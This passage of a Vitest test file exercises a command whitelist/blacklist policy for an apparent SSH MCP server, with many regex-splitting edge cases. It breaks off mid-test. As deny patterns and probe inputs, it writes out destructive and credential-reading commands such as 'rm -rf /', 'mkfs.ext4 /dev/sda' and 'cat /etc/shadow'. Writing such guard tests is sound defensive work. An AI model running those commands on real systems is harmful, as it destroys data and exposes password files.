import { readFileSync } from "node:fs";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { enforcePolicy, isPolicyConfigured } from "../policy.js";

describe("enforcePolicy", () => {
  beforeEach(() => {
    vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "");
    vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "");
    vi.stubEnv("SSH_MCP_COMMAND_ALLOW_SHELL_SYNTAX", "");
  });
  afterEach(() => {
    vi.unstubAllEnvs();
  });

  describe("default (no env)", () => {
    it("allows any command when no policy is set", () => {
      expect(() => enforcePolicy("ls -la")).not.toThrow();
      expect(() => enforcePolicy("rm -rf /tmp/foo")).not.toThrow();
      expect(() => enforcePolicy("anything; goes")).not.toThrow();
    });

    it("isPolicyConfigured returns false", () => {
      expect(isPolicyConfigured()).toBe(false);
    });
  });

  describe("whitelist only", () => {
    it("allows commands that match a whitelist pattern", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( .*)?,^df.*,^uptime$");
      expect(() => enforcePolicy("ls")).not.toThrow();
      expect(() => enforcePolicy("ls -la /var/log")).not.toThrow();
      expect(() => enforcePolicy("df -h")).not.toThrow();
      expect(() => enforcePolicy("uptime")).not.toThrow();
    });

    it("blocks commands that match none of the whitelist patterns", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls( .*)?,^df.*");
      expect(() => enforcePolicy("rm -rf /")).toThrow(/does not match any pattern in SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("cat /etc/passwd")).toThrow(/SSH_MCP_COMMAND_WHITELIST/);
    });

    it("error message includes the configured patterns", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls,^df");
      expect(() => enforcePolicy("rm foo")).toThrow(/Configured patterns: \^ls, \^df/);
    });
  });

  describe("blacklist only", () => {
    it("allows commands that don't match any blacklist pattern", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,^shutdown,^reboot");
      expect(() => enforcePolicy("ls -la")).not.toThrow();
      expect(() => enforcePolicy("df -h")).not.toThrow();
    });

    it("blocks commands that match a blacklist pattern", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,^shutdown");
      expect(() => enforcePolicy("rm -rf /")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("shutdown now")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
    });

    it("error message identifies which pattern matched", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^ls,^rm ,^cat ");
      expect(() => enforcePolicy("rm -rf /tmp")).toThrow(/pattern "\^rm "/);
    });

    it("preserves trailing whitespace in patterns (^rm blocks rm but not rmdir)", () => {
      // This was a real bug: trim() stripped the trailing space and ^rm matched rmdir.
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ");
      expect(() => enforcePolicy("rm -rf /tmp")).toThrow();
      expect(() => enforcePolicy("rmdir /tmp/empty")).not.toThrow();
    });
  });

  describe("both whitelist and blacklist", () => {
    it("requires the command to pass both checks", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls,^find ,^cat ");
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "/etc/shadow");
      // In whitelist, not in blacklist -> allowed
      expect(() => enforcePolicy("ls /var/log")).not.toThrow();
      expect(() => enforcePolicy("cat /var/log/messages")).not.toThrow();
      // In whitelist but ALSO in blacklist -> blocked by blacklist
      expect(() => enforcePolicy("cat /etc/shadow")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
      // Not in whitelist -> blocked by whitelist before blacklist even runs
      expect(() => enforcePolicy("rm /etc/shadow")).toThrow(/SSH_MCP_COMMAND_WHITELIST/);
    });
  });

  describe("regex handling", () => {
    it("ignores empty / whitespace entries between commas", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls,,  ,^df");
      expect(() => enforcePolicy("ls")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
      expect(() => enforcePolicy("rm")).toThrow();
    });

    it("one malformed whitelist entry refuses every command, even ones a valid sibling allows", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "(unclosed,^df");
      expect(() => enforcePolicy("df -h")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("df -h")).toThrow(/"\(unclosed"/);
    });

    it("one malformed blacklist entry refuses every command instead of dropping the entry", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,(unclosed");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).toThrow(/Fix or unset the variable/);
    });

    it("patterns without ^/$ are substring matches", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "passwd");
      expect(() => enforcePolicy("cat /etc/passwd")).toThrow();
      expect(() => enforcePolicy("ls -la")).not.toThrow();
    });
  });

  describe("comma handling in pattern lists", () => {
    it("keeps a comma inside a character class (the documented [,] form)", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^foo[,]bar$");
      expect(() => enforcePolicy("foo,bar")).not.toThrow();
      // Split at the comma this was `^foo[` (dropped) plus a live `]bar$`.
      expect(() => enforcePolicy("reboot # ]bar")).toThrow(/does not match any pattern/);
    });

    it("keeps a comma in a {m,n} quantifier", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a{1,3}$");
      expect(() => enforcePolicy("aaa")).not.toThrow();
      expect(() => enforcePolicy("aaaa")).toThrow(/does not match any pattern/);
      expect(() => enforcePolicy("3}")).toThrow(/does not match any pattern/);
    });

    it("keeps an open-ended {m,} quantifier and still splits after it", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a{2,}$,^df$");
      expect(() => enforcePolicy("aaaa")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
      expect(() => enforcePolicy("a")).toThrow(/does not match any pattern/);
    });

    it("keeps an escaped comma, and an escaped ] does not end the class", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a\\,b$,^x[\\],]y$");
      expect(() => enforcePolicy("a,b")).not.toThrow();
      expect(() => enforcePolicy("x,y")).not.toThrow();
      expect(() => enforcePolicy("x]y")).not.toThrow();
    });

    it("an escaped backslash does not escape the delimiter after it", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a\\\\$,^df$");
      expect(() => enforcePolicy("a\\")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    it("still splits existing lists, including the literal-brace {,n} form", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a{,^df$, ^uptime$");
      expect(() => enforcePolicy("a{")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
      expect(() => enforcePolicy("uptime")).not.toThrow();
    });

    it("an unterminated class fails closed rather than guessing where it ends", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^a[b,^rm ");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_BLACKLIST/);
    });

    // Each value has an unclosed `[` whose class would otherwise run on to a later `]`, merging
    // the entries between into one valid regex so the deny entries silently stop applying.
    it.each([
      ["a later entry has its own class", "^rm[,^reboot,^mkfs[.]"],
      ["the typo has members before the comma", "^rm[x,^reboot,^mkfs[.]"],
      ["a later entry only ends in ]", "^rm[,^reboot,x]"],
      ["the only later entry escapes its [", "^rm[,reboot\\[1]"],
      ["one plain entry follows", "^rm[,reboot]"],
      ["the [ comes before the comma", "^rm[a[,]"],
      ["the next entry is only an anchor", "^rm[,^]"],
      // Measured: these two compile as ONE pattern (a class that never denies `rm`), and the
      // content heuristic does NOT catch them -- their comma is followed only by shell
      // punctuation. Only the "another entry follows" rule refuses them, so they pin that rule
      // and are why the documented `[,]` form is not accepted in a multi-entry list.
      ["a swallow with letters before the comma", "^rm[abc,>],^df"],
      ["a swallow with only punctuation after the comma", "^rm[,>|],^df"],
    ])("fails closed when a class may have swallowed entries: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      for (const command of ["reboot now", "mkfs.ext4 /dev/sda", "rm -rf /", "ls"]) {
        expect(() => enforcePolicy(command)).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_BLACKLIST/);
      }
    });

    it("the same ambiguity in a whitelist fails closed too", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^ls[,^df,^du[.]");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
    });

    it("the ambiguity error names the class and both ways to fix it", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm[,^reboot,^mkfs[.]");
      expect(() => enforcePolicy("ls")).toThrow(/"\[,\^reboot,\^mkfs\[\.\]"/);
      expect(() => enforcePolicy("ls")).toThrow(/escape it as \\\[/);
      expect(() => enforcePolicy("ls")).toThrow(/write it as \\,/);
    });

    it.each([
      ["^a[,:]b$", "a:b"],
      ["^a[, ]b$", "a b"],
      ["^[^,]+$", "abc"],
      ["^[0-9,]+$", "1,2"],
      ["^[a-z,]+$", "a,b"],
      ["^a[,\\s]b$", "a b"],
      // KNOWN WART (deferred): `^[a-z,_]+$` is refused even as a SINGLE pattern, though no
      // comma in the value could be a delimiter, because `_` after the class comma trips
      // PATTERN_TEXT_AFTER_CLASS_COMMA. Pre-existing; narrowing it needs a classifier
      // redesign, not a row here.
    ])("still accepts the unambiguous class in %j", (pattern, command) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", pattern);
      expect(() => enforcePolicy(command)).not.toThrow();
    });

    it("pins the splitPatternList docstring's single-entry examples exactly as stated", () => {
      // Refused even single-entry: pattern-like text follows the class comma.
      for (const pattern of ["^[a-z,_]+$", "^[,a-z]+$"]) {
        vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", pattern);
        expect(() => enforcePolicy("a"), pattern).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      }
      // Accepted: only `]` or punctuation after the comma, or the comma escaped.
      for (const [pattern, command] of [
        ["^[a-z_,]+$", "a_b,c"],
        ["^[a-z,. -]+$", "a, b."],
        ["^[a-z\\,_]+$", "a_b,c"],
      ]) {
        vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", pattern);
        expect(() => enforcePolicy(command), pattern).not.toThrow();
      }
    });

    it("refuses an unescaped [,] class as soon as a sibling entry follows, and says so", () => {
      // The `[,]` idiom is fine alone (row above), but in a LIST its comma is
      // indistinguishable from a delimiter, so it is refused -- the error names the class
      // and points at `\,`. The escaped form is accepted in a list. README documents this.
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^foo[,]bar$,^df$");
      expect(() => enforcePolicy("df")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("df")).toThrow(/ambiguous character class/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^foo[\\,]bar$,^df$");
      expect(() => enforcePolicy("foo,bar")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    it("does not refuse an unescaped [,] class that is the only pattern in the list", () => {
      // No comma in the value could be a delimiter, so the single-pattern case is unaffected.
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^foo[,]bar$");
      expect(() => enforcePolicy("foo,bar")).not.toThrow();
    });

    it("an escaped comma keeps working where an unescaped one is ambiguous", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^[a\\,b]$,^df$");
      expect(() => enforcePolicy("b")).not.toThrow();
      expect(() => enforcePolicy(",")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    it("applies to the blacklist too", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^foo[,]bar$");
      expect(() => enforcePolicy("foo,bar")).toThrow(/SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("x ]bar")).not.toThrow();
    });

    // `^echo \{1,2\}$` reads as one literal-brace pattern, but its comma is a delimiter: split,
    // it was `^echo \{1` plus a live `2\}$`, a substring match that allowed `rm -rf ~ 2}`.
    it.each([
      ["escaped brace closed by an escaped brace", "^echo \\{1,2\\}$"],
      ["escaped brace closed by a bare brace", "^echo \\{1,2}$"],
      ["the brace spans a sibling entry", "^ls$,^echo \\{a,b\\}$"],
    ])("fails closed on a comma inside escaped braces in a whitelist: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of ["rm -rf ~ 2}", "echo {1,2}", "ls"]) {
        expect(() => enforcePolicy(command), command).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      }
    });

    it("the escaped-brace refusal names the braces and points at \\,", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{1,2\\}$");
      expect(() => enforcePolicy("ls")).toThrow(/"\\\{1,2\\\}"/);
      expect(() => enforcePolicy("ls")).toThrow(/write it as \\,/);
    });

    // Under a blacklist the split can only deny MORE (each half is a deny of its own), while
    // refusing the list fails closed for EVERY command -- so the split is accepted there.
    it("the same escaped-brace comma in a blacklist is accepted and split", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,^echo \\{1,2\\}$");
      expect(() => enforcePolicy("ls")).not.toThrow();
      for (const command of ["rm -rf /", "echo {1,2}", "x 2}"]) {
        expect(() => enforcePolicy(command), command).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      }
    });

    it("a lone escaped-brace entry in a blacklist is accepted and still denies its literal text", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^echo \\{1,2\\}$");
      expect(() => enforcePolicy("echo {1,2}")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    // `[{],[}]` (and `\{,\}`) denies any command containing a brace; it worked at 83d42bb.
    it.each([
      ["class form", "[{],[}]"],
      ["escaped form", "\\{,\\}"],
    ])("a brace-deny blacklist is accepted: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      expect(() => enforcePolicy("ls {")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls }")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    it.each([
      ["class form", "[{],[}]"],
      ["escaped form", "\\{,\\}"],
    ])("the same brace pair in a whitelist is still refused: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      expect(() => enforcePolicy("ls {")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
    });

    it("a class-form refusal says literal braces and suggests reordering or merging", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "[{],[}]");
      const message = (() => {
        try {
          enforcePolicy("ls");
        } catch (err) {
          return (err as Error).message;
        }
        return "";
      })();
      expect(message).toContain('"[{],[}]" (ambiguous literal braces:');
      expect(message).not.toContain("escaped braces");
      expect(message).toContain(
        "if the entries are separate, put the closing-brace entry first or merge them into one class such as [{}]",
      );
    });

    it("an escaped-form refusal keeps saying escaped braces, without the class advice", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{1,2\\}$");
      expect(() => enforcePolicy("ls")).toThrow(/ambiguous escaped braces/);
      expect(() => enforcePolicy("ls")).not.toThrow(/merge them into one class/);
    });

    // The advice is about a class-form OPENER, whatever closes it: `[{],\}` is as likely two
    // entries as `[{],[}]` is.
    it("a class opener closed by an escaped brace still gets the separate-entries advice", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "[{],\\}");
      expect(() => enforcePolicy("ls")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("ls")).toThrow(/merge them into one class such as \[\{\}\]/);
    });

    // `\\}` is an escaped backslash then a BARE `}`: with a class opener neither end is an escape,
    // so the alternation refusal says "literal", not "escaped".
    it("an alternation refusal reads an escaped backslash before } as a bare closer", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^x[{]$,^b|c\\\\}$");
      expect(() => enforcePolicy("ls")).toThrow(/ambiguous literal braces: the comma between them is split/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^x[{]$,^b|c\\}$");
      expect(() => enforcePolicy("ls")).toThrow(/ambiguous escaped braces: the comma between them is split/);
    });

    // A split renumbers capture groups: in `\{\2(a),(b)\1\}` read whole, `\2` is a forward
    // reference (empty) and `\1` is `a`, so it denies `{a,ba}`; split, `\2` is an octal escape and
    // `\1` is `b`, so neither half matches and `{a,ba}` was ALLOWED. Refused instead.
    it.each([
      ["numeric, crossing the comma", "\\{\\2(a),(b)\\1\\}", "{a,ba}"],
      ["named", "^rm ,\\{(?<n>a),\\k<n>\\}", "{a,a}"],
      ["unclosed escaped brace", "\\{(a),\\1", "{a,a"],
      ["alternation span", "\\{\\2(a)$,^(b)|\\1\\}", "x"],
      // Both references sit OUTSIDE the braces but the merged entry still renumbers them.
      ["outside the span", "\\2x\\{(c),\\}(b)\\1", "x{c,}bc"],
    ])("a blacklist brace span with a backreference fails closed: %s", (_name, value, command) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      expect(() => enforcePolicy(command)).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).toThrow(/backreference/);
      expect(() => enforcePolicy("ls")).toThrow(/write it as \\,/);
    });

    it.each([
      ["backreference, no brace span", "(a)\\1,^rm "],
      ["brace span elsewhere, backreference in its own entry", "(a)\\1,\\{,\\}"],
      ["escaped comma keeps the brace one entry", "\\{\\2(a)\\,(b)\\1\\}"],
      ["\\1 inside a class is an octal escape, not a reference", "\\{[\\1]x,\\}"],
    ])("a blacklist backreference that crosses no split is accepted: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    it("the escaped-comma backreference blacklist denies its one-entry match", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "\\{\\2(a)\\,(b)\\1\\}");
      expect(() => enforcePolicy("{a,ba}")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
    });

    it("an escaped comma inside escaped braces is one entry", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{1\\,2\\}$,^df$");
      expect(() => enforcePolicy("echo {1,2}")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
      expect(() => enforcePolicy("rm -rf ~ 2}")).toThrow(/does not match any pattern/);
    });

    it("escaped braces closed before the delimiter still split normally", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{a\\}$,^x\\{b},^df$");
      expect(() => enforcePolicy("echo {a}")).not.toThrow();
      expect(() => enforcePolicy("x{b}")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    it("a plain a{1,2} quantifier is unchanged, alone and in a list", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a{1,2}$");
      expect(() => enforcePolicy("aa")).not.toThrow();
      expect(() => enforcePolicy("aaa")).toThrow(/does not match any pattern/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^a{1,2}$,^df$");
      expect(() => enforcePolicy("a")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    it("an escaped brace inside a class is class content, not tracked", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^x[\\{]$,^df$");
      expect(() => enforcePolicy("x{")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    // A counted quantifier's `}` belongs to the quantifier, so it cannot close an escaped `\{`
    // in an earlier entry -- `{2}` used to, and the whole list was refused as misconfigured.
    it.each([
      ["a comma-less quantifier after an escaped brace", "^echo \\{$,^a{2}$", ["echo {", "aa"], ["a", "aaa"]],
      [
        "a quantifier in a later anchored entry",
        "^jq \\{,^cat log-[0-9]{4}\\.txt$",
        ["jq {", "jq {.a}", "cat log-2026.txt"],
        ["cat log-26.txt"],
      ],
      ["a literal bare-brace pair in the next entry", "^echo \\{$,^a{x}$", ["echo {", "a{x}"], ["ax"]],
    ])("a quantifier's brace never closes an escaped brace: %s", (_name, value, allowed, denied) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of allowed) expect(() => enforcePolicy(command), command).not.toThrow();
      for (const command of denied) {
        expect(() => enforcePolicy(command), command).toThrow(/does not match any pattern/);
      }
    });

    // Unanchored, so the `^` rule below does not end the escaped brace: only the quantifier and
    // bare-brace handling keep these `}` from closing it. A blacklist, so the unclosed brace is fine.
    it.each([
      ["a comma-less quantifier", "^echo \\{$,a{2}$", "aa"],
      ["a comma quantifier", "^echo \\{$,a{1,2}$", "a"],
      ["a literal bare-brace pair", "^echo \\{$,a{x}$", "a{x}"],
    ])("an unanchored entry's brace never closes an escaped brace: %s", (_name, value, denied) => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", value);
      expect(() => enforcePolicy("echo {")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy(denied)).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    // A comma followed by `^` cannot be a literal comma: `,^` matches nothing in one regex, so
    // the one-entry reading is dead and the split is the only one that means anything.
    it("escaped braces in separate ^-anchored entries are two entries", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{$,^echo \\}$");
      expect(() => enforcePolicy("echo {")).not.toThrow();
      expect(() => enforcePolicy("echo }")).not.toThrow();
      expect(() => enforcePolicy("rm -rf ~ }")).toThrow(/does not match any pattern/);
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{$, ^echo \\}$");
      expect(() => enforcePolicy("echo }")).not.toThrow();
    });

    // Unclosed, the split still leaves a live tail: `^echo \{1,2$` became `^echo \{1` plus `2$`,
    // which allows any command ending in 2. Under a whitelist that broadens what runs, so it is
    // refused; under a blacklist the tail only denies more, and `a\{1,2` stays accepted.
    it("an unclosed escaped brace with a comma fails closed in a whitelist", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{1,2$");
      for (const command of ["rm -rf ~ 2", "echo {1", "ls"]) {
        expect(() => enforcePolicy(command), command).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      }
      expect(() => enforcePolicy("ls")).toThrow(/"\\\{1,2\$"/);
    });

    it("an unclosed escaped brace with a comma is accepted in a blacklist", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^echo \\{1,2$");
      expect(() => enforcePolicy("echo {1")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls 2")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    it("an unclosed escaped brace before an anchored entry is accepted in a whitelist", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo \\{$,^ls,df");
      expect(() => enforcePolicy("echo {")).not.toThrow();
      expect(() => enforcePolicy("ls")).not.toThrow();
      expect(() => enforcePolicy("df")).not.toThrow();
    });

    // Patterns compile without the `m` flag, so `$` is the end of the string and `$,` can never
    // match as one literal-comma pattern: like `,^`, the split is the only live reading. These
    // were allowed before the escaped-brace checks and must stay allowed.
    it.each([
      ["^printf \\{$,uptime", "printf {", "uptime"],
      ["^echo \\{$,ls", "echo {", "ls"],
    ])("a comma right after an end anchor is a delimiter in a whitelist: %s", (value, first, second) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      expect(() => enforcePolicy(first)).not.toThrow();
      expect(() => enforcePolicy(second)).not.toThrow();
      expect(() => enforcePolicy("df")).toThrow(/does not match any pattern/);
    });

    // `\$` is a literal dollar, so `\$,` can be a literal comma and the open brace keeps the
    // unclosed-brace refusal: split, `^price \{\$` plus a live `1` would allow any command with a 1.
    it("an escaped dollar before the comma gets no end-anchor pass", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^price \\{\\$,1");
      expect(() => enforcePolicy("rm -rf ~ 1")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("ls")).toThrow(/unclosed escaped brace/);
    });

    // Inside an alternation the one-entry reading is NOT dead: `^x\{$,^b|c\}$` read whole
    // matches `c}` through its second branch, while the split allows `^x\{$` and `^b|c\}$`.
    // The readings disagree, so a whitelist refuses; a blacklist's split denies at least as much.
    it.each([
      ["after ,^", "^x\\{$,^b|c\\}$"],
      ["after $,", "^x\\{$,b|c\\}$"],
      ["closed by a bare brace", "^x\\{$,^b|c}$"],
      ["a group opened before the comma", "^(x\\{$,^b|c\\})$"],
    ])("an alternation between the dead comma and the brace closer fails closed in a whitelist: %s", (_n, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      expect(() => enforcePolicy("c}")).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy("c}")).toThrow(/a "\|" branch could still match/);
    });

    // A `|` BEFORE the dead comma, inside the open escaped brace, is just as live: split,
    // `^x\{a|$` matches every command (its `$` branch); read whole, only `x{a...` (the
    // `$,^b\}$` branch is dead). No closer is needed for the readings to disagree.
    it.each([
      ["before $,", "^x\\{a|$,^b\\}$", "anything"],
      ["before ,^", "^x\\{a|b,^c\\}$", "zb"],
      ["before $, with no closer", "^x\\{a|$,^b", "anything"],
      ["a group closed before the | that opened before the brace", "^(x\\{a)|b$,^c", "zb"],
    ])("an alternation between the open brace and the dead comma fails closed in a whitelist: %s", (_n, value, cmd) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      expect(() => enforcePolicy(cmd)).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      expect(() => enforcePolicy(cmd)).toThrow(/a "\|" branch could still match/);
    });

    it.each([
      ["a group opened after the brace holds the | before the comma", "^x\\{(a|b)$,^c", ["x{a", "c"], "zb"],
      // `x{a|b` itself is refused for its shell `|`, so only the second entry is probed here.
      ["an escaped | before the comma", "^x\\{a\\|b$,^c", ["c"], "zb"],
      ["a | in a class before the comma", "^x\\{a[|]b$,^c", ["c"], "zb"],
    ])("a | the backward check does not reach is accepted: %s", (_n, value, allowed, denied) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of allowed) expect(() => enforcePolicy(command), command).not.toThrow();
      expect(() => enforcePolicy(denied)).toThrow(/not in SSH_MCP_COMMAND_WHITELIST|not allowed|whitelist/i);
    });

    it.each([
      ["a group opened after the comma keeps both branches dead", "^x\\{$,^(b|c)\\}$", ["x{"]],
      ["the | comes after the brace closer", "^x\\{$,^y\\}$|^z", ["x{", "y}", "z"]],
      ["no closer follows", "^x\\{$,^b|c", ["x{", "b", "c"]],
    ])("an alternation the brace check does not reach is accepted: %s", (_n, value, allowed) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of allowed) expect(() => enforcePolicy(command), command).not.toThrow();
    });

    it("the alternation case is accepted in a blacklist", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^x\\{$,^b|c\\}$");
      expect(() => enforcePolicy("x{")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("zc}")).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      expect(() => enforcePolicy("ls")).not.toThrow();
    });

    // A literal brace written as a class is the same trap as `\{`: `^echo [\{],2\}$` split into
    // `^echo [\{]` plus a live `2\}$` that allowed any command containing `2}`.
    it.each([
      ["escaped brace in a class, escaped closer", "^echo [\\{],2\\}$"],
      ["bare brace in a class, escaped closer", "^echo [{],2\\}$"],
      ["bare brace in a class, bare closer", "^echo [{]1,2}$"],
      ["class opener, class closer", "^echo [{]1,2[}]$"],
      ["escaped opener, class closer", "^echo \\{1,2[}]$"],
      ["the class brace spans a sibling entry", "^ls$,^echo [{]a,b[\\}]$"],
    ])("fails closed on a comma inside class-form braces in a whitelist: %s", (_name, value) => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", value);
      for (const command of ["x 2}", "rm -rf ~ 2}", "echo {1,2}", "ls"]) {
        expect(() => enforcePolicy(command), command).toThrow(/MISCONFIGURED: SSH_MCP_COMMAND_WHITELIST/);
      }
      // "escaped" only when a top-level `\{` / `\}` is one of the ends; "literal" otherwise.
      expect(() => enforcePolicy("ls")).toThrow(/ambiguous (escaped|literal) braces/);
    });

    it("the same class-form brace comma in a blacklist is accepted and split", () => {
      vi.stubEnv("SSH_MCP_COMMAND_BLACKLIST", "^rm ,^echo [{],2}$");
      expect(() => enforcePolicy("ls")).not.toThrow();
      for (const command of ["rm -rf /", "echo {", "x 2}"]) {
        expect(() => enforcePolicy(command), command).toThrow(/Command blocked by SSH_MCP_COMMAND_BLACKLIST/);
      }
    });

    it("an unclosed class-form brace with a comma fails closed in a whitelist only", () => {
      vi.stubEnv("SSH_MCP_COMMAND_WHITELIST", "^echo [{]1,2$");
